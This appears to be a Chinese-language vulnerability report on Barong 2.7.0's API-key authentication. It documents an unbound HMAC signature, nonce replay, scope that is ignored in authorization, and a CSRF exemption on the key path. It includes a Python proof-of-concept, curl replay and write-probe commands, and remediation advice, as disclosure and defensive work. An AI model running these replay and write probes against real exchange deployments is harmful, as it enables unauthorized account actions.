# Barong 2.7.0 API-key 通道：签名不绑定请求 / nonce 不消费 / scope 不参与授权

## 0. 结论速览

Barong（Openware，交易所会员/管理 API 层）的 API-key 认证通道使用三个头：

```
X-Auth-Apikey:    <kid>
X-Auth-Nonce:     <毫秒时间戳>
X-Auth-Signature: <hex HMAC-SHA256(secret, str(nonce_ms) + kid)>
```

三处设计缺陷（相互独立，需分别验证）：

| # | 缺陷 | 代码位置 | 现象 |
|---|------|----------|------|
| 1 | 签名不绑定 method / path / body | `app/services/api_keys_verifier.rb`：`data = nonce.to_s + kid` | 同一组头换端点/动词/body 仍 200 |
| 2 | 服务端不消费 nonce，只校验 ±5000ms 窗口 | 同上，无存储/去重 | 同组头 1s 内两次均 200；6s 后 nonce_expired |
| 3 | key 的 `scope` 从不参与授权 | `lib/barong/authorize.rb`：`validate_permissions!` 只看 `user.role`；`app/models/user.rb#as_payload` 不含 scope | read key 可写；admin key 在 management/admin 命名空间与普通 member 完全等价 |

附带第 4 点：API-key 路径豁免 CSRF —— `api_key_owner` 分支不调 `validate_csrf`，因此 key 写 200 而仅 cookie 同写 401 `authz.missing_csrf_token`。

**可利用上限**：只能操作 key 持有者本人账号（resource 各 controller 全部 `current_user` 作用域，无 uid 对象入口；api_keys 增删改、2FA 开关、改密、删号均有 TOTP/old_password 门）。无跨用户、无管理域、无资金、无命令执行 → 定级 low。真实风险在"集成方拿到 read key = 拿到该会员全部写权限"以及"截获一次签名 = 5s 内任意重放"。

---

## 1. 前置条件

- 目标暴露 Barong 会员 API：`/api/v2/barong/*`（Peatio 资金面在 `/api/v2/peatio/*`）。
- 一个自控会员账号（state=active，2FA 可开启）。
- 至少一个自己创建过的 API key：`POST /api/v2/barong/resource/api_keys`（create 需要有效 TOTP），响应返回 kid 与 secret（secret 只回显一次）。
- 网络直连：`curl --noproxy '*'`。平台/企业 CONNECT 代理会吞头或改写，出现 422 假阴性。
- 时钟对齐：nonce 用 `now + 1500~4000 ms` 补偿 RTT；落后服务端 >5s 直接 `authz.nonce_expired`。

---

## 2. 复现脚本

```python
#!/usr/bin/env python3
# Barong API-key 通道取证脚本：阳性 / 阴性对照 / nonce 重放 / 签名不绑请求 / scope 探针
import hmac, hashlib, json, time, urllib.request, urllib.error

HOST = "https://exchange.ex5.com"      # 替换为目标 API 主机
BASE = HOST + "/api/v2/barong"
KID  = "<KID>"                          # API key id
KEY  = "<SECRET>"                       # API key secret（勿入库/勿外传）
NONCE_SKEW_MS = 3000                    # 补偿 RTT

def sign(nonce: int) -> str:
    # 关键：消息体只有 nonce + kid，不含 method/path/body
    return hmac.new(KEY.encode(), (str(nonce) + KID).encode(), hashlib.sha256).hexdigest()

def send(method="GET", path="/resource/users/me", body=None,
         nonce=None, kid=KID, secret=KEY, sig_override=None, extra=None, url=None):
    n = nonce if nonce is not None else int(time.time() * 1000) + NONCE_SKEW_MS
    sig = sig_override or hmac.new(secret.encode(), (str(n) + kid).encode(),
                                   hashlib.sha256).hexdigest()
    headers = {
        "X-Auth-Apikey": kid,
        "X-Auth-Nonce": str(n),
        "X-Auth-Signature": sig,
        "Accept": "application/json",
    }
    if extra:
        headers.update(extra)
    data = None
    if body is not None:
        headers["Content-Type"] = "application/json"
        data = json.dumps(body).encode()
    req = urllib.request.Request(url or (BASE + path), data=data, headers=headers, method=method)
    try:
        with urllib.request.urlopen(req, timeout=20) as r:
            return r.status, r.read().decode(errors="replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode(errors="replace")

if __name__ == "__main__":
    # ① 阳性：通道被真实采纳
    print("① positive       :", send())
    # ② 阴性：错 secret
    print("② bad secret     :", send(secret="wrong-secret"))
    # ③ 阴性：随机 kid
    print("③ random kid     :", send(kid="0000000000000000", secret="x"))
    # ④ 阴性：只带 apikey（缺 nonce/sig）
    print("④ missing headers:", send(extra={"X-Auth-Nonce": "", "X-Auth-Signature": ""}))
    # ⑤ nonce 过旧
    print("⑤ stale nonce    :", send(nonce=int(time.time() * 1000) - 30000))
    # ⑥ 重放：同一组签名头连发两次（间隔 1s）
    n = int(time.time() * 1000) + NONCE_SKEW_MS
    print("⑥ replay #1      :", send(nonce=n))
    time.sleep(1)
    print("⑥ replay #2      :", send(nonce=n))
    # ⑦ 签名不绑请求：同一 nonce 换 PUT + 不同 body
    print("⑦ same nonce PUT :", send(method="PUT", body={"data": json.dumps({"language": "en"})}, nonce=n))
    # ⑧ CSRF 差分：不带任何 key 头的写
    req = urllib.request.Request(BASE + "/resource/users/me",
                                 data=json.dumps({"data": "{}"}).encode(),
                                 headers={"Content-Type": "application/json"}, method="PUT")
    try:
        urllib.request.urlopen(req, timeout=20)
    except urllib.error.HTTPError as e:
        print("⑧ cookie write   :", e.code, e.read().decode())
```

### 关键请求（可直接 curl）

```bash
NONCE=$(( $(date +%s%3N) + 3000 ))
SIG=$(python3 -c "import hmac,hashlib,sys;print(hmac.new(sys.argv[1].encode(),(sys.argv[2]+'<KID>').encode(),hashlib.sha256).hexdigest())" '<SECRET>' "$NONCE")

curl -sS --noproxy '*' -i \
  -H "X-Auth-Apikey: <KID>" \
  -H "X-Auth-Nonce: $NONCE" \
  -H "X-Auth-Signature: $SIG" \
  -H "Accept: application/json" \
  "https://<API_HOST>/api/v2/barong/resource/users/me"
```

---

## 3. 判据表

| 观测 | 判定 |
|------|------|
| 200 + 613B 本人 JSON（`role`/`uid`/`state`/`otp`） | 通道被真实采纳 |
| 422 `{"errors":["authz.invalid_api_key_headers"]}` | 三头不全（常见于代理吞头） |
| 401 `{"errors":["authz.invalid_signature"]}` | secret 与 kid 不匹配 / nonce 编码错 |
| 401 `{"errors":["authz.unexistent_apikey"]}` | kid 不存在或已删 |
| 401 `{"errors":["authz.nonce_expired"]}` | nonce 落后 >5s（时钟/补偿问题），也可能已消费 |
| 同一 nonce 连发两次都 200 | **nonce 未消费 → 可重放** |
| 同一 nonce 换 method/path/body 仍 200 | **签名不绑定请求** |
| 匿名 PUT → 401 `authz.missing_csrf_token`，带 key 同写 → 200 且回读仍在 | **API-key 路径豁免 CSRF** |
| read-scope key 发 PUT → 200 且 data 落库 | **scope 不参与授权** |
| admin-scope key 打 `/management/*`、`/admin/*` → 401 38B `authz.permission_denied` / 39B `authz.invalid_permission`（与 member 会话基线逐字节相同） | scope 不越权，管理域被前缀 block（证伪支路，别重复投入） |

---

## 4. 写操作取证与复原

```bash
# 带签名头写 marker
curl -sS --noproxy '*' -X PUT \
  -H "X-Auth-Apikey: <KID>" -H "X-Auth-Nonce: $NONCE" -H "X-Auth-Signature: $SIG" \
  -H "Content-Type: application/json" \
  -d '{"data":"{\"language\":\"en\",\"probe\":\"probe_ok\"}"}' \
  "https://<API_HOST>/api/v2/barong/resource/users/me"

# 用新 nonce 回读确认落库，然后复原
curl ... -d '{"data":"{\"language\":\"en\"}"}' -X PUT .../resource/users/me
```

只动自控账号自身 data/labels/profile 等**无 OTP 门**字段；api_keys、2FA、改密、删号、提现均有二次验证，不要浪费请求。

---

## 5. 源码对账要点（用来向开发/甲方解释，也用来判断同类实现）

- `app/services/api_keys_verifier.rb`：`data = nonce.to_s + kid`；nonce 只比较 `(now - nonce).abs <= 5000`，**无 Redis/DB 去重**。
- `lib/barong/authorize.rb`：`api_key_owner` 分支跳过 `validate_csrf!`；`validate_permissions!` 入参只有 `user.role + path 前缀 + verb`，全程未读 key 的 scope。
- `app/models/user.rb#as_payload`：`uid/username/email/referral_id/role/level/state`，**不含 scope** —— 即 scope 就算传进来也进不了授权决策。
- `app/controllers/authorize_controller.rb`：`management` 在认证**前**按 raw path 前缀 block（401 permission_denied），API-key 同样被拦。

---

## 6. 修复建议

1. 签名摘要纳入 `method + path + body_sha256`（或至少 body hash 与 path）。
2. 服务端消费 nonce：Redis `SETNX apikey:{kid}:nonce:{n} 1 EX 10`，失败即拒。
3. scope 与动作联合授权：`read` 拒绝非 GET/HEAD；按 scope 白名单裁剪可访问路径。
4. API-key 路径对敏感操作（改密/2FA/api_keys 增删/提现）同样强制 TOTP 或 old_password。
5. 缩短窗口至 1~2s，审计 `kid + nonce + method + path`，对同 nonce 多路径报警。

---

## 7. 证伪条件

- 同一签名头第二次请求返回 401 `nonce_expired` → nonce 已被消费，重放结论错。
- 同一 nonce 换 method/path/body 返回 401 `invalid_signature` → 签名已绑定请求，缺陷 1 不成立。
- read-scope key 的写请求返回 401/403，或 data 未落库 → scope 已强制，缺陷 3 不成立。
- admin-scope key 在 `/management`、`/admin` 返回 200 业务 JSON → 存在管理域越权，**应上调严重度**（本次实测未出现，全部 38B/39B）。